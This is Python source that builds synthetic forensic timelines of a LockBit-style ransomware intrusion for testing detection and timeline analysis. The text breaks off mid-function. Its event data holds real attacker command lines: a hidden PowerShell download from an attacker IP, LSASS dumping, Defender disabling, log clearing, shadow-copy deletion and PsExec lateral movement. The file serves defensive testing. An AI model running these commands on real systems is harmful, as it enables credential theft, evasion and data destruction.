"""Synthetic evidence generator.

Builds a deterministic, LockBit-style intrusion across three hosts (DC01, WS01,
WS02) and renders it as the two artefacts an examiner typically has:

* ``plaso.jsonl``    - ``psort.py -o json_line`` style export (EVTX + $MFT + $UsnJrnl)
* ``hayabusa.jsonl`` - ``hayabusa json-timeline -L`` style export (EVTX rule hits)

plus ``ground_truth.json`` holding the *true* timeline, the true phase claims and
the injected anti-forensic artefacts.

Scenarios
---------
S0 clean intrusion | S1 log clearing (1102 + 104) | S2 disabled Sysmon channel |
S3 $SI timestomping | S4 +2h clock skew (4616) | S5 all of S1-S4 combined.

Run ``python -m src.synthetic_gen --scenario all --out data``.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import random
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Iterator

from src.schema import (
    CH_DEFENDER,
    CH_RDP_LSM,
    CH_SECURITY,
    CH_SYSMON,
    CH_SYSTEM,
    HAYABUSA_CHANNEL_ABBR,
    MFT_ATTR_FN,
    MFT_ATTR_SI,
    FindingKind,
    Phase,
    claim_id_for,
    decode_usn_reasons,
    evtx_key,
    format_windows_time,
    hayabusa_field_map,
    mft_key,
    usn_key,
)

UTC = timezone.utc
T0 = datetime(2026, 3, 14, 1, 0, 0, tzinfo=UTC)
DOMAIN = "corp.local"
ATTACKER_IP = "185.220.101.47"
HOST_IP = {"DC01": "10.0.10.5", "WS01": "10.0.10.21", "WS02": "10.0.10.22"}
HOST_ROLE = {"DC01": "domain_controller", "WS01": "endpoint", "WS02": "endpoint"}
HOST_USER = {"WS01": "alice", "WS02": "bob", "DC01": "svc_sccm"}
CHANNELS = (CH_SECURITY, CH_SYSTEM, CH_SYSMON, CH_DEFENDER, CH_RDP_LSM)

SCENARIOS: dict[str, str] = {
    "S0": "Clean LockBit-style intrusion (no anti-forensics)",
    "S1": "Log clearing: Security (1102) and System (104) logs wiped on WS01",
    "S2": "Disabled event channel: Sysmon silenced on WS01 (silent gap)",
    "S3": "Timestomping: $STANDARD_INFORMATION of the payload back-dated on WS01",
    "S4": "Clock skew: WS02 system clock moved +2h (Event 4616)",
    "S5": "Combined anti-forensics (S1 + S2 + S3 + S4)",
}
MUTATIONS: dict[str, tuple[str, ...]] = {
    "S0": (),
    "S1": ("clear",),
    "S2": ("disable",),
    "S3": ("stomp",),
    "S4": ("skew",),
    "S5": ("clear", "disable", "stomp", "skew"),
}

SKEW_OFFSET = timedelta(hours=2)
STOMP_TO = datetime(2025, 6, 1, 10, 0, 0, tzinfo=UTC)  # whole-second value, typical of tools

PROVIDER = {
    CH_SECURITY: "Microsoft-Windows-Security-Auditing",
    CH_SYSTEM: "Service Control Manager",
    CH_SYSMON: "Microsoft-Windows-Sysmon",
    CH_DEFENDER: "Microsoft-Windows-Windows Defender",
    CH_RDP_LSM: "Microsoft-Windows-TerminalServices-LocalSessionManager",
}
EVENTLOG_PROVIDER = "Microsoft-Windows-Eventlog"
EVTX_FILE = {
    CH_SECURITY: "Security.evtx",
    CH_SYSTEM: "System.evtx",
    CH_SYSMON: "Microsoft-Windows-Sysmon%4Operational.evtx",
    CH_DEFENDER: "Microsoft-Windows-Windows Defender%4Operational.evtx",
    CH_RDP_LSM: "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx",
}
EVENT_TEXT = {
    1: "Process Create",
    2: "File creation time changed",
    10: "Process accessed",
    11: "File created",
    21: "Remote Desktop Services: Session logon succeeded",
    104: "The System log file was cleared.",
    1102: "The audit log was cleared.",
    4616: "The system time was changed.",
    4624: "An account was successfully logged on.",
    4625: "An account failed to log on.",
    4634: "An account was logged off.",
    4672: "Special privileges assigned to new logon.",
    4688: "A new process has been created.",
    4769: "A Kerberos service ticket was requested.",
    5001: "Real-time Protection is disabled.",
    7036: "Service state change.",
    7045: "A service was installed in the system.",
}

USN_FILE_CREATE = 0x100
USN_RENAME_OLD = 0x1000
USN_RENAME_NEW = 0x2000
USN_BASIC_INFO = 0x8000

LB3_WS01 = "\\ProgramData\\lb3.exe"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
WEVTUTIL = "C:\\Windows\\System32\\wevtutil.exe"
LOCKBIT_PASS = "0f4e7a1c9b2d"

Rule = tuple[str, str, tuple[str, ...]]  # Hayabusa (RuleTitle, Level, MitreTactics)


# --------------------------------------------------------------------------- #
# Internal event representation
# --------------------------------------------------------------------------- #


@dataclass
class SynthEvent:
    kind: str                         # evtx | mft | usn
    host: str
    true_time: datetime
    phase: Phase | None = None
    channel: str = ""
    event_id: int = 0
    data: dict[str, str] = field(default_factory=dict)
    rules: list[Rule] = field(default_factory=list)
    provider: str = ""
    path: str = ""                    # MFT path (current name) for FS events
    name: str = ""                    # USN record file name
    file_ref: str = ""
    attr: str = ""                    # SI | FN
    reason: int = 0
    note: str = ""
    logged: bool = True               # False: never written (channel disabled)
    destroyed: bool = False           # True: written, later wiped (log cleared)
    record_id: int | None = None
    usn: int | None = None
    recorded_time: datetime | None = None

    @property
    def raw_time(self) -> datetime:
        return self.recorded_time or self.true_time

    @property
    def present(self) -> bool:
        return self.logged and not self.destroyed

    def key(self) -> str:
        if self.kind == "evtx":
            return evtx_key(self.host, self.channel, self.record_id)
        if self.kind == "mft":
            return mft_key(self.host, self.file_ref, self.attr, "Creation Time")
        return usn_key(self.host, self.usn)

    def summary(self) -> str:
        if self.kind == "evtx":
            detail = self.data.get("CommandLine") or self.data.get("TargetFilename") or self.data.get(
                "TargetUserName") or self.data.get("ServiceName") or ""
            return f"{self.channel.split('/')[0].split('-')[-1]} {self.event_id} {detail}".strip()
        if self.kind == "mft":
            return f"$MFT {self.attr} Creation {self.path}"
        return f"USN {'|'.join(decode_usn_reasons(self.reason))} {self.name}"


def _file_ref(host: str, path: str) -> str:
    """Deterministic MFT reference ``entry-sequence`` for a path (no RNG consumed)."""
    h = hashlib.sha256(f"{host}|{path.lower()}".encode()).hexdigest()
    return f"{60_000 + int(h[:6], 16) % 180_000}-{1 + int(h[6:8], 16) % 12}"


def _parent(path: str) -> str:
    return path.rsplit("\\", 1)[0] or "\\"


class _Timeline:
    def __init__(self, rng: random.Random) -> None:
        self.rng = rng
        self.events: list[SynthEvent] = []

    def t(self, minutes: float) -> datetime:
        """Attack-relative time with a non-zero sub-second component."""
        return T0 + timedelta(minutes=minutes, microseconds=self.rng.randint(1, 999_999))

    def _when(self, when: float | datetime) -> datetime:
        return when if isinstance(when, datetime) else self.t(when)

    def evtx(self, host: str, channel: str, eid: int, when: float | datetime, data: dict,
             phase: Phase | None = None, rules: list[Rule] | tuple = (),
             provider: str | None = None, note: str = "") -> SynthEvent:
        ev = SynthEvent("evtx", host, self._when(when), phase, channel=channel, event_id=eid,
                        data={k: str(v) for k, v in data.items()}, rules=list(rules),
                        provider=provider or PROVIDER[channel], note=note)
        self.events.append(ev)
        return ev

    def process(self, host: str, when: float, image: str, cmd: str, phase: Phase | None,
                rules: list[Rule], *, parent: str = CMD, user: str = "CORP\\svc_backup",
                security: bool = False) -> list[SynthEvent]:
        """Sysmon 1 and (optionally) the matching Security 4688 for one process."""
        pid = self.rng.randint(1200, 9800)
        t = self.t(when)
        rules = list(rules) or [("Proc Exec", "info", ())]
        out = [self.evtx(host, CH_SYSMON, 1, t, {
            "Image": image, "CommandLine": cmd, "ParentImage": parent, "User": user, "ProcessId": pid,
        }, phase, rules)]
        if security:
            out.append(self.evtx(host, CH_SECURITY, 4688, t + timedelta(milliseconds=1200 + self.rng.randint(0, 800)), {
                "SubjectUserName": user.split("\\")[-1], "NewProcessId": hex(pid), "NewProcessName": image,
                "CommandLine": cmd, "ParentProcessName": parent,
            }, phase, rules))
        return out

    def mft_create(self, host: str, path: str, when: datetime, phase: Phase | None = None,
                   note: str = "") -> list[SynthEvent]:
        ref = _file_ref(host, path)
        out = []
        for attr in ("SI", "FN"):
            ev = SynthEvent("mft", host, when, phase, channel="MFT", path=path, file_ref=ref, attr=attr, note=note)
            self.events.append(ev)
            out.append(ev)
        return out

    def usn(self, host: str, path: str, when: datetime, reason: int, phase: Phase | None = None,
            name: str | None = None, note: str = "") -> SynthEvent:
        ev = SynthEvent("usn", host, when, phase, channel="UsnJrnl", path=path,
                        name=name or path.rsplit("\\", 1)[-1], file_ref=_file_ref(host, path),
                        reason=reason, note=note)
        self.events.append(ev)
        return ev


# --------------------------------------------------------------------------- #
# Baseline: background noise + the intrusion itself
# --------------------------------------------------------------------------- #


def _cadence(rng: random.Random, start: float, end: float, step: float, jitter: float = 0.35) -> Iterator[float]:
    t = start
    while t < end:
        yield t + rng.uniform(-jitter, jitter) * step
        t += step


_BENIGN_PROCS = (
    ("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
     "C:\\Windows\\System32\\services.exe", "NT AUTHORITY\\SYSTEM"),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer --lang=en-US",
     "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "{user}"),
    ("C:\\Windows\\System32\\taskhostw.exe", "taskhostw.exe Install $(Arg0)",
     "C:\\Windows\\System32\\svchost.exe", "{user}"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"", "C:\\Windows\\explorer.exe", "{user}"),
    (PS, "powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\CorpIT\\inventory.ps1\"",
     "C:\\Windows\\System32\\svchost.exe", "NT AUTHORITY\\SYSTEM"),
    ("C:\\Windows\\System32\\conhost.exe", "\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1",
     CMD, "{user}"),
    ("C:\\Windows\\System32\\SearchProtocolHost.exe",
     "\"C:\\Windows\\system32\\SearchProtocolHost.exe\" Global\\UsGthrFltPipeMssGthrPipe5",
     "C:\\Windows\\System32\\SearchIndexer.exe", "NT AUTHORITY\\SYSTEM"),
)


def _benign_sysmon(tl: _Timeline, host: str, minutes: float) -> None:
    image, cmd, parent, user = tl.rng.choice(_BENIGN_PROCS)
    user = user.replace("{user}", f"CORP\\{HOST_USER[host]}")
    tl.evtx(host, CH_SYSMON, 1, minutes, {"Image": image, "CommandLine": cmd, "ParentImage": parent,
                                          "User": user, "ProcessId": tl.rng.randint(1200, 9800)},
            rules=[("Proc Exec", "info", ())])


def _benign_security(tl: _Timeline, host: str, minutes: float) -> None:
    user = HOST_USER[host]
    pick = tl.rng.randrange(5)
    if pick == 0:
        eid, data, rules = 4624, {"TargetUserName": "SYSTEM", "TargetDomainName": "NT AUTHORITY", "LogonType": 5,
                                  "IpAddress": "-", "WorkstationName": "-", "LogonProcessName": "Advapi"}, \
            [("Logon (Service) *Creds in memory*", "info", ())]
    elif pick == 1:
        eid, data, rules = 4672, {"SubjectUserName": "SYSTEM",
                                  "PrivilegeList": "SeAssignPrimaryTokenPrivilege SeTcbPrivilege"}, \
            [("Admin Logon", "info", ())]
    elif pick == 2:
        eid, data, rules = 4634, {"TargetUserName": user, "LogonType": 7}, [("Logoff", "info", ())]
    elif pick == 3:
        eid, data, rules = 4624, {"TargetUserName": user, "TargetDomainName": "CORP", "LogonType": 7,
                                  "IpAddress": "127.0.0.1", "WorkstationName": host}, \
            [("Logon (Unlock) *Creds in memory*", "info", ())]
    else:
        eid, data, rules = 4688, {"SubjectUserName": user, "NewProcessName": "C:\\Windows\\System32\\backgroundTaskHost.exe",
                                  "CommandLine": "\"C:\\Windows\\system32\\backgroundTaskHost.exe\" "
                                                 "-ServerName:BackgroundTaskHost.WebAccountProvider",
                                  "ParentProcessName": "C:\\Windows\\System32\\svchost.exe"}, \
            [("Proc Exec", "info", ())]
    tl.evtx(host, CH_SECURITY, eid, minutes, data, rules=rules)


def _benign_dc(tl: _Timeline, minutes: float) -> None:
    ws = tl.rng.choice(["WS01", "WS02"])
    pick = tl.rng.randrange(3)
    if pick == 0:
        tl.evtx("DC01", CH_SECURITY, 4624, minutes, {
            "TargetUserName": f"{ws}$", "TargetDomainName": "CORP", "LogonType": 3, "IpAddress": HOST_IP[ws],
            "WorkstationName": "-", "AuthenticationPackageName": "Kerberos"}, rules=[("Logon (Network)", "info", ())])
    elif pick == 1:
        tl.evtx("DC01", CH_SECURITY, 4634, minutes, {"TargetUserName": f"{ws}$", "LogonType": 3},
                rules=[("Logoff", "info", ())])
    else:
        tl.evtx("DC01", CH_SECURITY, 4769, minutes, {
            "TargetUserName": f"{HOST_USER[ws]}@CORP.LOCAL", "ServiceName": "cifs/FS01",
            "IpAddress": f"::ffff:{HOST_IP[ws]}", "TicketEncryptionType": "0x12"},
            rules=[("Kerberos Service Ticket Requested", "info", ())])


def _benign_system(tl: _Timeline, host: str, minutes: float) -> None:
    svc = tl.rng.choice(["Windows Update", "Background Intelligent Transfer Service",
                         "WinHTTP Web Proxy Auto-Discovery Service"])
    tl.evtx(host, CH_SYSTEM, 7036, minutes, {"param1": svc, "param2": tl.rng.choice(["running", "stopped"])})


def _background(tl: _Timeline) -> None:
    rng = tl.rng
    for m in _cadence(rng, -4, 80, 9):
        _benign_sysmon(tl, "WS01", m)
    for m in _cadence(rng, -3, 80, 9):
        _benign_security(tl, "WS01", m)
    for m in _cadence(rng, -2, 80, 40):
        _benign_system(tl, "WS01", m)
    for m in _cadence(rng, -4, 80, 16):
        _benign_sysmon(tl, "WS02", m)
    for m in _cadence(rng, -3, 80, 24):
        _benign_security(tl, "WS02", m)
    for m in _cadence(rng, 10, 80, 45):
        _benign_system(tl, "WS02", m)
    for m in _cadence(rng, -5, 80, 26):
        _benign_dc(tl, m)
    for m in _cadence(rng, 0, 80, 45):
        _benign_system(tl, "DC01", m)

    # Legitimate w32time synchronisation on the DC: a sub-second 4616 that must NOT alarm.
    sync = tl.t(33.3)
    tl.evtx("DC01", CH_SECURITY, 4616, sync, {
        "SubjectUserName": "LOCAL SERVICE", "ProcessName": "C:\\Windows\\System32\\svchost.exe",
        "PreviousTime": format_windows_time(sync - timedelta(milliseconds=350)),
        "NewTime": format_windows_time(sync)}, rules=[("System Time Was Changed", "low", ("Evas",))])

    # Benign file-system activity: user documents created weeks earlier, browser temp files.
    tl.mft_create("WS01", "\\Users\\alice\\Documents\\Q1_report.docx.lockbit",
                  datetime(2026, 2, 10, 9, 14, 7, 518_223, tzinfo=UTC))
    tl.mft_create("WS02", "\\Users\\bob\\Documents\\Budget_2026.xlsx.lockbit",
                  datetime(2026, 1, 22, 15, 2, 41, 90_312, tzinfo=UTC))
    for m, n in ((25.3, 4821), (52.7, 4977)):
        tl.usn("WS01", f"\\Users\\alice\\AppData\\Local\\Temp\\chrome_BITS_{n}.tmp", tl.t(m), USN_FILE_CREATE)


def _intrusion(tl: _Timeline) -> None:
    IA, EX, DE, CA, LM, IM = (Phase.INITIAL_ACCESS, Phase.EXECUTION, Phase.DEFENSE_EVASION,
                              Phase.CREDENTIAL_ACCESS, Phase.LATERAL_MOVEMENT, Phase.IMPACT)

    # -- Initial access: RDP brute force from the internet against WS01 ----------
    for i, (m, user) in enumerate(((2.0, "administrator"), (2.6, "admin"), (3.2, "svc_backup"))):
        rules: list[Rule] = [("Logon Failure (Wrong Password)", "low", ("CredAccess",))]
        if i == 0:
            rules.append(("Failed Logon From Public IP", "med", ("InitAccess",)))
        tl.evtx("WS01", CH_SECURITY, 4625, m, {
            "TargetUserName": user, "TargetDomainName": "CORP", "LogonType": 10, "IpAddress": ATTACKER_IP,
            "WorkstationName": "kali", "Status": "0xc000006d", "SubStatus": "0xc000006a"}, IA, rules)
    tl.evtx("WS01", CH_SECURITY, 4624, 5.0, {
        "TargetUserName": "svc_backup", "TargetDomainName": "CORP", "LogonType": 10, "IpAddress": ATTACKER_IP,
        "WorkstationName": "kali", "LogonProcessName": "User32"}, IA,
        [("Logon (RemoteInteractive (RDP)) *Creds in memory*", "info", ("LatMov",)),
         ("External Remote RDP Logon from Public IP", "high", ("InitAccess",))])
    tl.evtx("WS01", CH_RDP_LSM, 21, 5.05, {"User": "CORP\\svc_backup", "SessionID": 2, "Address": ATTACKER_IP},
            IA, [("RDP Logon", "info", ("LatMov",))])

    # -- Execution: discovery, payload + tooling download ------------------------
    tl.process("WS01", 9.0, "C:\\Windows\\System32\\whoami.exe", "whoami /all", EX,
               [("Whoami Execution", "med", ("Disc",))])
    tl.process("WS01", 12.0, PS,
               "powershell.exe -nop -w hidden -c \"iwr http://185.220.101.47/lb3.exe -OutFile "
               "C:\\ProgramData\\lb3.exe; iwr http://185.220.101.47/PsExec64.exe -OutFile "
               "C:\\ProgramData\\PsExec64.exe\"", EX,
               [("Suspicious PowerShell Download", "high", ("Exec",))], security=True)
    created = tl.t(12.4)
    tl.mft_create("WS01", LB3_WS01, created, EX)
    tl.usn("WS01", LB3_WS01, created + timedelta(milliseconds=2), USN_FILE_CREATE, EX)
    tl.evtx("WS01", CH_SYSMON, 11, created + timedelta(milliseconds=40), {
        "Image": PS, "TargetFilename": "C:" + LB3_WS01, "CreationUtcTime": format_windows_time(created)}, EX,
        [("Exe Dropped In Staging Dir", "med", ("Exec",))])

    # -- Defense evasion: Defender real-time protection off -------------------------
    tl.process("WS01", 18.0, PS, "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true "
               "-DisableIOAVProtection $true", DE, [("Defender Disabled via PowerShell", "high", ("Evas",))])
    tl.evtx("WS01", CH_DEFENDER, 5001, 18.3, {"Product Name": "Microsoft Defender Antivirus"}, DE,
            [("Defender Real-Time Protection Disabled", "high", ("Evas",))])

    # -- Credential access: LSASS minidump via comsvcs -----------------------------
    rundll = "C:\\Windows\\System32\\rundll32.exe"
    tl.process("WS01", 30.0, rundll, "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 "
               "C:\\ProgramData\\l.dmp full", CA, [("LSASS Dump via Comsvcs", "crit", ("CredAccess",))],
               parent=PS, security=True)
    tl.evtx("WS01", CH_SYSMON, 10, 30.05, {
        "SourceImage": rundll, "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1FFFFF",
        "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\comsvcs.dll+2b2a"}, CA,
        [("LSASS Access", "high", ("CredAccess",))])
    tl.evtx("WS01", CH_SYSMON, 11, 30.2, {"Image": rundll, "TargetFilename": "C:\\ProgramData\\l.dmp"}, CA,
            [("Dump File Created", "high", ("CredAccess",))])

    # -- Lateral movement: PsExec to DC01 and WS02 as da_admin ---------------------
    psx = "C:\\ProgramData\\PsExec64.exe"
    tl.process("WS01", 40.0, psx, f"{psx} \\\\DC01 -accepteula -u CORP\\da_admin -s cmd /c "
               "\"net group \\\"Domain Admins\\\" /domain\"", LM, [("PsExec Lateral Movement", "high", ("LatMov",))])
    copy_cmd = "cmd /c copy \\\\WS01\\c$\\ProgramData\\lb3.exe C:\\Windows\\Temp\\lb3.exe"
    tl.process("WS01", 46.0, psx, f"{psx} \\\\WS02 -accepteula -u CORP\\da_admin -s {copy_cmd}", LM,
               [("PsExec Lateral Movement", "high", ("LatMov",))], security=True)
    for host, m in (("DC01", 40.3), ("WS02", 46.3)):
        tl.evtx(host, CH_SECURITY, 4624, m, {
            "TargetUserName": "da_admin", "TargetDomainName": "CORP", "LogonType": 3,
            "IpAddress": HOST_IP["WS01"], "WorkstationName": "WS01", "AuthenticationPackageName": "NTLM"},
            LM, [("Logon (Network)", "info", ())])
        tl.evtx(host, CH_SYSTEM, 7045, m + 0.2, {
            "ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe", "ServiceType": "user mode service",
            "StartType": "demand start", "AccountName": "LocalSystem"}, LM,
            [("PsExec Service Installation", "high", ("Exec",))])
    tl.process("WS02", 47.0, CMD, copy_cmd, LM, [("Copy From Admin Share", "high", ("LatMov",))],
               parent="C:\\Windows\\PSEXESVC.exe", user="CORP\\da_admin")

    # -- Impact: WS02 first, then WS01 ------------------------------------------
    for host, m, payload, user, docs in (
        ("WS02", 58.0, "C:\\Windows\\Temp\\lb3.exe", "CORP\\da_admin", "\\Users\\bob\\Documents"),
        ("WS01", 66.0, "C:\\ProgramData\\lb3.exe", "CORP\\svc_backup", "\\Users\\alice\\Documents"),
    ):
        tl.process(host, m, payload, f"{payload} -pass {LOCKBIT_PASS}", IM,
                   [("Process From Temp Dir", "med", ("Exec",))], parent="C:\\Windows\\PSEXESVC.exe",
                   user=user, security=(host == "WS01"))
        tl.process(host, m + 0.5, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet",
                   IM, [("Shadow Copy Deletion", "crit", ("Impact",))], parent=payload, user=user)
        doc = f"{docs}\\{'Budget_2026.xlsx' if host == 'WS02' else 'Q1_report.docx'}"
        tl.usn(host, doc + ".lockbit", tl.t(m + 2.0), USN_RENAME_OLD, IM, name=doc.rsplit("\\", 1)[-1])
        tl.usn(host, doc + ".lockbit", tl.t(m + 2.2), USN_RENAME_NEW, IM, name=doc.rsplit("\\", 1)[-1] + ".lockbit")
        note = f"{docs}\\Restore-My-Files.txt"
        t_note = tl.t(m + 4.0)
        tl.mft_create(host, note, t_note, IM)
        tl.usn(host, note, t_note + timedelta(milliseconds=3), USN_FILE_CREATE, IM)
        tl.evtx(host, CH_SYSMON, 11, t_note + timedelta(milliseconds=30), {"Image": payload, "TargetFilename": "C:" + note},
                IM, [("Ransom Note Created", "crit", ("Impact",))])


# --------------------------------------------------------------------------- #
# Anti-forensic mutations
# --------------------------------------------------------------------------- #


def _inject_clear(tl: _Timeline) -> list[SynthEvent]:
    """S1 (part 1): attacker wipes the Security and System logs on WS01 with wevtutil."""
    DE = Phase.DEFENSE_EVASION
    tl.process("WS01", 44.80, WEVTUTIL, "wevtutil.exe cl Security", DE,
               [("Security Log Cleared via Wevtutil", "high", ("Evas",))])
    sec = tl.evtx("WS01", CH_SECURITY, 1102, 44.85, {
        "SubjectUserName": "svc_backup", "SubjectDomainName": "CORP", "SubjectLogonId": "0x3e7a1"}, DE,
        [("Security Log Cleared", "high", ("Evas",))], provider=EVENTLOG_PROVIDER)
    tl.process("WS01", 44.90, WEVTUTIL, "wevtutil.exe cl System", DE,
               [("System Log Cleared via Wevtutil", "high", ("Evas",))])
    sys_ = tl.evtx("WS01", CH_SYSTEM, 104, 44.95, {
        "SubjectUserName": "svc_backup", "SubjectDomainName": "CORP", "Channel": "System"}, DE,
        [("System Log Cleared", "high", ("Evas",))], provider=EVENTLOG_PROVIDER)
    return [sec, sys_]


def _apply_clear(tl: _Timeline, clears: list[SynthEvent], gt_tamper: list[dict]) -> None:
    """S1 (part 2): destroy every record that preceded each clear event in its channel."""
    for clear_ev in clears:
        kind = FindingKind.LOG_CLEARED_1102 if clear_ev.event_id == 1102 else FindingKind.LOG_CLEARED_104
        wiped = [e for e in tl.events if e.host == clear_ev.host and e.kind == "evtx"
                 and e.channel == clear_ev.channel and e.true_time < clear_ev.true_time and e.logged]
        for e in wiped:
            e.destroyed = True
        start = min((e.true_time for e in wiped), default=clear_ev.true_time)
        gt_tamper.append({"kind": kind.value, "host": "WS01", "channel": clear_ev.channel,
                          "start": start.isoformat(), "end": clear_ev.true_time.isoformat(),
                          "description": f"{clear_ev.channel} log cleared ({len(wiped)} records destroyed)"})


def _inject_disable(tl: _Timeline, gt_tamper: list[dict]) -> None:
    """S2: attacker disables the Sysmon channel on WS01 for ~45 minutes."""
    DE = Phase.DEFENSE_EVASION
    off = tl.process("WS01", 19.5, WEVTUTIL, "wevtutil.exe sl Microsoft-Windows-Sysmon/Operational /e:false", DE,
                     [("Event Log Channel Disabled", "high", ("Evas",))], security=True)[0]
    on_t = tl.t(64.0)
    tl.evtx("WS01", CH_SECURITY, 4688, on_t, {
        "SubjectUserName": "svc_backup", "NewProcessId": hex(4242), "NewProcessName": WEVTUTIL,
        "CommandLine": "wevtutil.exe sl Microsoft-Windows-Sysmon/Operational /e:true", "ParentProcessName": CMD},
        DE, [("Event Log Channel Re-enabled", "med", ("Evas",)), ("Proc Exec", "info", ())])
    silenced = [e for e in tl.events if e.host == "WS01" and e.channel == CH_SYSMON
                and off.true_time < e.true_time < on_t]
    for e in silenced:
        e.logged = False
    gt_tamper.append({"kind": FindingKind.SILENT_GAP.value, "host": "WS01", "channel": CH_SYSMON,
                      "start": off.true_time.isoformat(), "end": on_t.isoformat(),
                      "description": f"Sysmon channel disabled ({len(silenced)} events never recorded)"})


def _inject_stomp(tl: _Timeline, gt_tamper: list[dict]) -> None:
    """S3: attacker back-dates $STANDARD_INFORMATION of lb3.exe (SetFileTime)."""
    DE = Phase.DEFENSE_EVASION
    si = next(e for e in tl.events if e.kind == "mft" and e.path == LB3_WS01 and e.attr == "SI")
    when = tl.t(17.0)
    tl.evtx("WS01", CH_SYSMON, 2, when, {
        "Image": PS, "TargetFilename": "C:" + LB3_WS01, "CreationUtcTime": format_windows_time(STOMP_TO),
        "PreviousCreationUtcTime": format_windows_time(si.true_time)}, DE,
        [("File Creation Time Changed", "med", ("Evas",))])
    tl.usn("WS01", LB3_WS01, when + timedelta(milliseconds=3), USN_BASIC_INFO, DE)
    si.recorded_time = STOMP_TO
    si.note = "timestomped"
    gt_tamper.append({"kind": FindingKind.TIMESTOMPING_SUSPECTED.value, "host": "WS01", "channel": "MFT",
                      "start": STOMP_TO.isoformat(), "end": si.true_time.isoformat(),
                      "description": "$SI creation time of lb3.exe back-dated"})


def _inject_skew(tl: _Timeline, gt_tamper: list[dict]) -> None:
    """S4: attacker jumps the WS02 clock forward two hours before detonation."""
    DE = Phase.DEFENSE_EVASION
    tl.process("WS02", 55.9, PS, "powershell.exe -c \"Set-Date -Date (Get-Date).AddHours(2)\"", DE,
               [("System Time Changed via PowerShell", "med", ("Evas",))], user="CORP\\da_admin")
    change = tl.t(56.0)
    ev = tl.evtx("WS02", CH_SECURITY, 4616, change, {
        "SubjectUserName": "da_admin", "ProcessName": PS,
        "PreviousTime": format_windows_time(change), "NewTime": format_windows_time(change + SKEW_OFFSET)}, DE,
        [("System Time Was Changed", "low", ("Evas",))])
    for e in tl.events:
        if e.host == "WS02" and e.true_time >= change and e.recorded_time is None:
            e.recorded_time = e.true_time + SKEW_OFFSET
    ev.recorded_time = change + SKEW_OFFSET
    gt_tamper.append({"kind": FindingKind.CLOCK_SKEW.value, "host": "WS02", "channel": CH_SECURITY,
                      "start": change.isoformat(), "end": change.isoformat(),
                      "description": "WS02 clock moved +2h before encryption"})


# --------------------------------------------------------------------------- #
# Scenario assembly
# --------------------------------------------------------------------------- #


def _assign_sequence_numbers(events: list[SynthEvent], seed: int) -> None:
    """EVTX record ids per (host, channel) and USNs per host, in true-time order.

    Events never written (disabled channel) receive no number, so the record
    sequence stays contiguous, exactly as on a real host.
    """
    base_rng = random.Random(seed + 1)
    bases = {(h, c): base_rng.randint(20_000, 90_000) for h in sorted(HOST_ROLE) for c in CHANNELS}
    usn_base = {h: base_rng.randint(10**9, 5 * 10**9) for h in sorted(HOST_ROLE)}
    for ev in sorted((e for e in events if e.logged), key=lambda e: (e.true_time, e.kind)):
        if ev.kind == "evtx":
            ev.record_id = bases[(ev.host, ev.channel)]
            bases[(ev.host, ev.channel)] += 1
        elif ev.kind == "usn":
            usn_base[ev.host] += 96 + (ev.true_time.microsecond % 160)
            ev.usn = usn_base[ev.host]


def build_scenario(scenario: str, seed: int = 42) -> tuple[list[SynthEvent], list[dict]]:
    if scenario not in SCENARIOS:
        raise ValueError(f"unknown scenario {scenario!r}; choose from {sorted(SCENARIOS)}")
    tl = _Timeline(random.Random(seed))
    _background(tl)
    _intrusion(tl)

    # Each mutation draws from its own RNG so that S5 reproduces S1-S4 exactly.
    # Order matters: the disabled channel must swallow the wevtutil events of the
    # clear, and the clear must then destroy the 4688 that disabled the channel.
    tamper: list[dict] = []
    mutations = MUTATIONS[scenario]
    clears: list[SynthEvent] = []
    if "stomp" in mutations:
        tl.rng = random.Random(f"{seed}:stomp")
        _inject_stomp(tl, tamper)
    if "skew" in mutations:
        tl.rng = random.Random(f"{seed}:skew")
        _inject_skew(tl, tamper)
    if "clear" in mutations:
        tl.rng = random.Random(f"{seed}:clear")
        clears = _inject_clear(tl)
    if "disable" in mutations:
        tl.rng = random.Random(f"{seed}:disable")
        _inject_disable(tl, tamper)
    if clears:
        _apply_clear(tl, clears, tamper)
    _assign_sequence_numbers(tl.events, seed)
    _ensure_unique_true_times(tl.events)
    return tl.events, tamper


def _ensure_unique_true_times(events: list[SynthEvent]) -> None:
    """Ground-truth ordering needs a strict order between distinct malicious events."""
    seen: dict[datetime, SynthEvent] = {}
    for ev in sorted((e for e in events if e.phase), key=lambda e: e.true_time):
        partner = seen.get(ev.true_time)
        same_instant = partner is not None and partner.kind == "mft" and ev.kind == "mft" \
            and partner.file_ref == ev.file_ref
        if partner is not None and not same_instant:
            raise AssertionError(f"duplicate true time for malicious events: {ev.summary()}")
        seen[ev.true_time] = ev


# --------------------------------------------------------------------------- #
# Rendering
# --------------------------------------------------------------------------- #

_EVT_NS = "http://schemas.microsoft.com/win/2004/08/events/event"
_EPOCH = datetime(1970, 1, 1, tzinfo=UTC)


def _epoch_us(dt: datetime) -> int:
    return (dt - _EPOCH) // timedelta(microseconds=1)


def _evtx_xml(ev: SynthEvent, fqdn: str) -> str:
    root = ET.Element("Event", xmlns=_EVT_NS)
    system = ET.SubElement(root, "System")
    ET.SubElement(system, "Provider", Name=ev.provider)
    ET.SubElement(system, "EventID").text = str(ev.event_id)
